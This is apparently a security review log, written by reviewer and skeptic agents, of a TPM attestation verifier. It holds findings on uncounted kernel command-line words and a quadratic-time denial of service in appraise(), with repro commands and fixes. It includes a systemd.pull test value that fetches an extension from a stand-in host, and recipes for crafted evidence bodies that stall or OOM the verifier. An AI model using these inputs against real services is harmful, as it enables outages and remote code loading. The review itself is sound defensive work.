- Root can also place an extension on disk without any measured word, which is the documented user-space limit.
- I rated it like DV-R04, which has the same limit. The gap predates round 4b.

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p4_systemd_pull_not_counted.py   -> p4_systemd_pull_not_counted.txt
bash p4_systemd_pull_generator.sh 'systemd.pull=tar,sysext,verify=no,runtime=yes:x:http://192.0.2.1/x.tar'   -> p4_systemd_pull_generator.txt (read-only container, no network)

**Suggested fix:** Add systemd.pull, systemd.pull.success_action and systemd.pull.failure_action to UNIT_CONTROL in src/tgos/policy/cmdline.py; the rd. form follows from the existing prefix handling. Add both forms to the IMG-1 word list in the tests. Take the key list from the binaries and generators in the image, not only from kernel-command-line(7), which is how this one was missed.

**Skeptic's reasoning:** CONFIRMED as a gap in the protected-only word list, severity medium -> low. The described effect does not occur on a default TGOS.

Re-run: identical. The protected line with systemd.pull= or rd.systemd.pull= is met with K-6 pass, while systemd.set_credential=import.pull:... fails K-6.

What the words really do (the reviewer ran only the generator):
- rd.systemd.pull= is inert. The image's initramfs contains no import generator, importd or sysext tool (s6_pull_ordering.txt).
- http:// forms: the import must finish before sysinit.target, but NetworkManager starts after it. The image's own systemd-analyze reports an ordering cycle in 75 of 75 simulated transactions (s6_pull_ordering_repeat.txt).
- http:// live, three boots: the HTTP server saw 0 requests and nothing was merged. In two of the boots SSH never came up (live/live_sk4bp.txt, live/serial-pull-http-1.txt, live/serial-pull-http-3.txt).
- file:// live with SELinux enforcing: systemd-importd fails with 'Failed to get system bus connection: Permission denied' and nothing is merged (live/live_pull_why.txt). The TGOS image's own policy has no rule that lets importd watch / or write /run/extensions or /var/lib/extensions (s6_selinux_policy.txt).
- It works only with enforcing=0 on the line as well, which K-6 does not count by the lead's decision. file:// then replaced a /usr file at boot, and the verdict for that line is still met (live/live_pull_why.txt, s6_pull_verdict.txt).

Root needs no word for the same result. The same extension unpacked into /var/lib/extensions was merged at boot (live/live_sk4bp.txt, step root-on-disk). That is the documented limit R10.

The VM was VIRTUAL and ran Fedora 45 with systemd 262.2 and NetworkManager, not the TGOS image. It has been deleted.

I still confirm it, because the IMG-1 rule counts every word that steers systemd on the protected entry, and the credential form of the same directive is counted. Adding systemd.pull and its two action words is right and carries no false-fail risk.

### D4BP-7 (low): Exact equivalents of two counted words pass K-6: noapic / nosmp / maxcpus=0 (nointremap) and page_poison=1 (init_on_alloc=0)

**Skeptic:** CONFIRMED (low)

**Scenario:** Round 4b counts nointremap and intremap=off on every line. In the TGOS kernel noapic, nosmp and maxcpus=0 set ioapic_is_disabled, and enable_IR_x2apic() then returns with 'Not enabling interrupt remapping due to skipped IO-APIC setup'. That is the same loss of interrupt remapping.

K-6 also counts init_on_alloc=0. page_poison=1 makes mem_debugging_and_hardening_init() clear init_on_alloc ('CONFIG_PAGE_POISONING is on, will take precedence over init_on_alloc'). The TGOS kernel has CONFIG_PAGE_POISONING=y and CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y.

All of these give met_on_virtual_tpm on both kinds of line. Practical value is small: nosmp and maxcpus=0 leave one CPU, DMA translation itself stays on, and poisoned pages do not hold stale data. Proven from machine code and source; not booted.

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p5_equivalents_not_counted.py   -> p5_equivalents_not_counted.txt
Kernel side: p1_kernel_proof.txt (parse_noapic, nosmp, maxcpus, disable_ioapic_support, enable_IR_x2apic, mm_init.c)

**Suggested fix:** Either count them: noapic, nosmp and maxcpus=0 in iommu_weakening() next to nointremap, and page_poison= with a kstrtobool true value next to init_on_alloc. Or record in the K-6 review why they are not counted although their equivalents are. noapic is an honest workaround on some old boards, so list it under false_fail_risks if it is counted.

**Skeptic's reasoning:** CONFIRMED, low, and now shown live on a throwaway VM. It was VIRTUAL, with emulated VT-d and interrupt remapping and Fedora's 7.2.11 kernel, and has been deleted (live/live_sk4bp.txt).

Results:
- Control: 'DMAR-IR: Enabled IRQ remapping in x2apic mode', 'heap alloc:on'.
- noapic: 'Not enabling interrupt remapping due to skipped IO-APIC setup'. The machine otherwise boots normally with 2 CPUs, SSH and six translated DMA groups. So noapic has the effect of nointremap and is usable in practice.
- page_poison=1: 'CONFIG_PAGE_POISONING is on, will take precedence over init_on_alloc and init_on_free', then 'heap alloc:off'.
- nosmp and maxcpus=0 I checked in the v7.3.5 source only. Both reach disable_ioapic_support(). They leave one CPU, so they are not practical.

The verifier side reproduces (rerun/p5_equivalents_not_counted-current.txt). nointremap itself is counted only since round 4b, and the engineer's list of words reviewed and not counted (evidence/fixes/round4b/verdict/k6_param_review.txt) mentions none of these four.

Practical impact is small: DMA translation stays on, and no Epic requirement is falsely passed.

Correction to the proposed fix: do not count page_poison=1. It is not an exact equivalent of init_on_alloc=0, because it overwrites every freed page. The KSPP recommended settings list it as hardening for kernels before 5.3 (https://kspp.github.io/Recommended_Settings). Counting it would create a new false failure of the D4BP-4 kind, so record it as reviewed and not counted. For noapic (and nosmp, maxcpus=0), either count it next to nointremap and list it in false_fail_risks, since it is an honest workaround on some old boards, or record why it is not counted.

## Review diff4b-system

Fresh-eyes SYSTEM review of the round-4b diff (service.py, cli.py, packaging/dashboard/*, lab/verifier-start.sh, lab/vm-start.sh, tests/test_image_runtime.py, tests/test_dashboard_packaging.py). Shared tree, lab VMs, podman storage and the lead verifier were left untouched (confirmed by start/end hashes: no in-scope src/tests/image/lab/packaging file changed); no VMs or extra verifiers were started; all repros are in-process or read-only. The full suite passes on a private copy (1221 passed, 1 skipped), and the P-SESS/DS-1/DV-R07 tests pass (26 passed).\n\nONE reproduced defect, S4B-1 (medium, availability). It answers the brief's 'any new crash path from attester data' question: round 4b replaced the O(1) remediation-token helpers in checks.py with kcmd.as_written(cmd, token), which rescans the whole parameter list per token, so evaluate()'s K-6/IO-1 remediation build is O(N^2) in the measured command-line length. A single <1 MiB evidence body (passing the now-linear DS-1 pre-scan) makes one appraise() take ~40 s (N=20k) to ~113 s (N=40k) vs 0.1-0.23 s pre-r4b; appraise() holds an appraisal slot the whole time, so two such bodies occupy both MAX_APPRAISALS slots and honest attesters' evidence uploads get 503 after APPRAISAL_WAIT=60 s. It needs only a software TPM and any measured line (protected or not). Same availability class as DS-1 (reviewer high / skeptic medium); rated medium per the brief's rubric (availability = medium/low). Root cause lives in the verdict engineer's files (not mine to edit) but manifests as the verifier-availability regression the system/protocol hardening exists to prevent.\n\nThe other three questions are reassuring (no finding):\n(1) The DS-1 JSON pre-scan IS linear for every body shape I tried (unterminated string + trailing brackets, lone-backslash flood, quote flood, bracket flood, escaped-newline-in-open-string: flat ~1 ms/MiB to 32 MiB) and still strict (0 over-max_depth valid bodies let through; genuine + 16-cert session + 2048-IOMMU-group bodies pass). prescan_probe.txt.\n(2) The per-source caps do not evade or lock out honest attesters: client_key, ClientSlots, the 429 session/connection refusals, the NAT burst margin, and the real agent's two-step flow behind an address at its limit all behave (26 tests pass; matches the engineer's live psess_*/nat_attest_live evidence). Two documented, non-defect observations: all of 127.0.0.0/8 collapses to one client (so all QEMU lab guests share one address's 64 sessions / 8 connections - documented, with a reverse-proxy escape hatch), and the agent's _post does not retry on 429/503 (pre-existing behaviour, not a round-4b change).\n(3) After=plymouth-quit.service plymouth-quit-wait.service adds no deadlock/cycle/delay: it is ordering-only (no Wants/Requires/Before), multi-user.target already waits for plymouth-quit-wait (Before=multi-user.target, TimeoutSec=0 in the image), so tgos-status adds no new edge; systemd-analyze reports no ordering cycle for the shipped unit, and the engineer's live boots cover plymouth present/absent/disabled/masked. The only hang case (H1: plymouth-quit.service masked) pre-exists the change and is a deliberately broken config. plymouth_cycle_check.txt.\n\nAll repro artifacts: C:\\Users\\user\\Claude Code\\Trusted Gaming Linux\\evidence\\fixes\\round4b\\review\\diff4b-system\\ (appraise_cost.{py,txt}, explore_cost.py, nonprotected_check.{py,txt}, prescan_probe.{py,txt}, plymouth_cycle_check.txt, unit-tests-psess-dvr07.txt, unit-suite-private-copy.txt).

### S4B-1 (medium): Round-4b as_written() remediation change makes Verifier.appraise() quadratic in command-line length: one <1 MiB evidence body ties up an appraisal slot for ~40-113 s (a verifier-availability DoS that defeats the PROTO-1/MAX_APPRAISALS bounding)

**Skeptic:** CONFIRMED (medium)

**Scenario:** A remote attester uploads ONE evidence body whose PCR-8 event-log event carries a measured kernel command line of N copies of 'intel_iommu=off' (or any switch that yields O(N) K-6/IO-1 findings: nopti, noefi, mem=, kgdb*, '--x' PID-1 words, etc.). The whole body is < 1 MiB and passes the (now linear) DS-1 pre-scan unchanged. Inside appraise(), evaluate() builds the K-6 and IO-1 remediations with kcmd.as_written(cmd, token) for each of the O(N) findings; as_written (src/tgos/policy/cmdline.py:325) rescans the whole parameter list (cmd.spelled()) per token, so the remediation build is O(N^2). This is a round-4b regression: pre-r4b used O(1) _first_token(f) / bad_iommu directly (src/tgos/policy/checks.py:1200 io_remedies and :1244 k6_tokens were changed to kcmd.as_written(...)). appraise() holds an appraisal slot for its whole duration (src/tgos/verifier/service.py do_POST acquires appraisal_slots before appraise() and releases after; MAX_APPRAISALS=2, APPRAISAL_WAIT=60). Two such bodies occupy both appraisal slots for ~2 minutes each; a third, honest evidence upload then waits APPRAISAL_WAIT=60 s and gets HTTP 503, so honest attesters cannot complete attestation. The body stays far below MAX_BODY=32 MiB (at N=40,000 it is 1.7 MiB); a body near the cap carries ~20x more words (N~2,000,000) -> hours per slot. Reaching appraise() needs only a software TPM (swtpm): the session's quote must verify, but NO trusted EK anchor is required, and the measured line need not carry tgos.mode=protected. The verdict stays not_met (this is availability, not an integrity bypass).

**Repro:** Inside tgos-lab, in-process through the real Verifier.appraise() (no network), comparing the pre-r4b snapshot with the shipped tree. Script: C:\Users\user\Claude Code\Trusted Gaming Linux\evidence\fixes\round4b\review\diff4b-system\appraise_cost.py ; outputs in appraise_cost.txt. Commands: `export WSL_UTF8=1 MSYS_NO_PATHCONV=1; wsl.exe -d tgos-lab -u root --exec bash -c 'cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-system; for n in 2000 8000 20000 40000; do PYTHONPATH=/srv/tgos-lab/repo/src:/srv/tgos-lab/repo/tests timeout 150 python3 -B appraise_cost.py /srv/tgos-lab/repo $n; done'`. Measured on the shipped tree: N=2,000 -> 0.26 s, N=8,000 -> 4.60 s, N=20,000 -> 39.95 s (body 0.9 MiB, ~APPRAISAL_WAIT), N=40,000 -> 112.82 s (body 1.7 MiB); pre-r4b snapshot /srv/tgos-lab/snap/pre-r4b-20261204: 0.01 / 0.05 / 0.11 / 0.23 s (linear). Non-protected line also affected: evidence/fixes/round4b/review/diff4b-system/nonprotected_check.py -> N=20,000 on fc45-generic = 41.08 s. Broader shape sweep (many switch families superlinear on the new tree, flat pre-r4b): evidence/fixes/round4b/review/diff4b-system/explore_cost.py. Cross-reference: the bootpath engineer's own evidence/fixes/round4b/bootpath/long_line_cost.txt already records '50,000 x intel_iommu=off  STILL RUNNING AFTER 120 s' on the new tree vs 0.2 s pre-r4b. The DS-1 pre-scan itself is linear and still strict (evidence/fixes/round4b/review/diff4b-system/prescan_probe.txt: flat ~1 ms/MiB on unterminated-string / backslash-flood / quote-flood / bracket-flood shapes, 0 over-deep bodies let through, honest bodies pass), so the pre-scan does NOT and cannot bound this cost.

**Suggested fix:** Root cause is in the verdict engineer's files (src/tgos/policy/{checks.py,cmdline.py}), which are out of my edit scope; reported for routing. Make kcmd.as_written O(1) per lookup instead of O(params): build a {normalised 'name=value' token -> spelling-as-written} map once per KernelCmdline (one O(n) pass, cached on the object) and have checks.py build k6_tokens (checks.py:1244) and io_remedies (checks.py:1200) by first de-duplicating their token lists (dict.fromkeys) and then doing one map lookup each. De-dup-first alone collapses N identical 'intel_iommu=off' violations to one lookup; the cached map also fixes the case of N distinct weakening switches. Add a regression test with a crafted long measured line and a wall-time bound on appraise()/evaluate() (mirroring DS-1's test_ds1_crafted_bodies_...). Optionally also cap the number of distinct remediation tokens emitted. Until fixed, a crafted evidence body can hold both appraisal slots for minutes, so the per-endpoint caps and memory bounds added for PROTO-1/P-SESS do not restore availability for the evidence path.

**Skeptic's reasoning:** CONFIRMED on the current tree (cmdline.py 1bc2448f9870, checks.py b518486be169, service.py a92adc3fb6a1). Severity stays medium. I could not refute it and the effect is larger than reported, but two statements in the finding are wrong and its proposed fix is not enough.
Evidence: evidence/fixes/round4b/skeptic/diff4b-system/ (C:\Users\user\Claude Code\Trusted Gaming Linux\evidence\fixes\round4b\skeptic\diff4b-system\). Every TPM used is VIRTUAL or simulated.

REPRODUCED
- Reviewer's scripts, only the temp directory changed (rerun_reviewer_repro.txt), protected line: 40,000 x intel_iommu=off (1.7 MiB body) takes 0.24 s before round 4b and 118 s now; 20,000 words (0.9 MiB) take 0.12 s and 27.9 s.
- Root cause as stated: as_written() rescans the whole line for every token (profile_eval.txt).
- Live, real `tgos verifier` process. One attacker address sends two 1.70 MiB bodies and closes both sockets at once; an honest attester (swtpm, trusted CA) at another address then tries. Before round 4b it is served at once (live-1). Now it gets six 503s in a row, each after 60 s, and is first served 392 s after the attack (live-2); 383 s when the attacker has an swtpm and a quote that verifies (live-3). The real agent makes one attempt with a 60 s timeout and no retry.
- This defeats the P-SESS per-address limits: the attack needs 2 connections and 2 sessions. For comparison, a flood of ordinary 30.7 MiB bodies from one address leaves the honest attester served 5 of 5 times (evidence/fixes/round4b/protocol/psess_appraisal_load.txt).
- Near the 32 MiB limit (near_cap.txt): with 750,000 words the loop makes about 18 of its 1.5 million as_written() calls per second, i.e. ~23 h per slot (EXTRAPOLATED from the measured rate). Peak RSS is 613 MiB, so MemoryMax=2G does not end it.

REACHABLE, more easily than the finding says: no TPM is needed, not even swtpm. _admit() only checks the AK signature over the session nonce. Software keys and an EK certificate from an unknown CA are enough, and the quote need not match the log (live-2: quote ok=False, still fully appraised). The default bind is 127.0.0.1, but docs/physical-validation.md runs the verifier with --host 0.0.0.0.

CORRECTIONS
1. 'Pre-r4b is linear' is true for protected lines only. On a non-protected line the old tree is quadratic too: iommu_allowlist_violations() (cmdline.py:415, old tree :398) evaluates cmd.protected, which scans the whole line, for every IOMMU word. 20,000 words: 13.9 s before, 42.4 s now. Live, two 0.91 MiB bodies of the word 'iommu': 212 s lockout on the pre-round-4b tree (live-4), 560 s now (live-5). So this is an older hole that round 4b made 2-3 times slower and extended to protected lines and to K-6 words.
2. Two 1.7 MiB bodies lock others out for about 6.5 minutes, not ~2 minutes, because both appraisals share the GIL.

THE PROPOSED FIX IS NOT ENOUGH (candidate 'fix-map' in other_paths.txt and live_nearcap.txt: as_written() through a map, nothing else). It leaves:
- 12-14 s for 20,000 words on non-protected lines (correction 1);
- 10.4 s for 20,000 words in K-4: checks.py:1024 rebuilds set(blocked) for every initcall_blacklist= word. This is also new in round 4b (k4_path.txt);
- memory: 1,000,000 distinct '--x' words (25 MiB body) then get a verifier limited to 2 GB OOM-killed after 8.8 s.

OLDER AND CHEAPER PROBLEM, found while testing fixes: iommu_weakening() writes one finding per comma element and each finding quotes the whole parameter, so the text is quadratic. ONE 0.28 MiB body with a single intel_iommu=off,off,... (20,000 elements), from a client without a TPM, gets a verifier with the lab unit's limits (MemoryMax=2G, no swap) OOM-killed in about 1 s. This happens on the pre-round-4b tree AND the current one (live_nearcap.txt). With 4,000 elements, a 0.12 MiB body returns a 122 MiB signed result. The policy lens's one-request OOM (review/diff4b-policy/p6b_one_request_oom.txt) needs about 29 MiB. Fix them together.

CANDIDATE FIX, tested only in a private copy (fix-complete.patch, applies cleanly to the current files; mktrees.sh rebuilds the trees):
- kcmd.parse() tokenises at most 16 KiB of a line longer than the 2,047 bytes the kernel keeps. Such a line is already malformed, so MB-2 fails anyway and no verdict can become met;
- as_written() for a whole list in one pass; cmd.protected and the K-4 and K-6 sets computed once;
- one IOMMU finding per parameter and effect. The 16 KiB bound alone still allows 489 MiB for a 0.12 MiB body.
Results:
- unit suite 1221 passed, 1 skipped, the same as the unpatched copy (fix_unit_suites.txt);
- in both live attacks the honest attester is served at once (live-6);
- near-cap bodies are answered in at most 1.1 s with at most 305 MiB (live_nearcap.txt);
- 14,022 crafted shapes take at most 0.04 s each (shape_sweep.txt);
- on 20,000 random lines of realistic length no status or verdict changed. 3,249 K-6 texts only lost repeated elements (fix_differential.txt).
Still needed in the repo: a regression test that bounds the time and the text size of evaluate() for crafted protected and non-protected lines, including one long IOMMU list.

SEVERITY: medium, for parity with PROTO-1, DS-1 and P-SESS. It is an unauthenticated loss of availability of the DEVELOPMENT verifier. The verdict stays not_met, and /healthz and session creation kept working. It is not low, because two small fire-and-forget requests are enough.

LAB NOTE: my first shape sweep had no memory limit. On 2026-12-08 at 04:28Z the kernel killed three of my own workers (global OOM in the shared WSL VM). The kernel log shows no other process killed and the policy skeptic's fix4b-sk4bp VM stayed up, but timings taken around then may be disturbed. Later heavy runs used capped cgroups. The repo's src, tests, data, tools, packaging, image, lab and bench are unchanged, and my scratch directory and processes are gone.

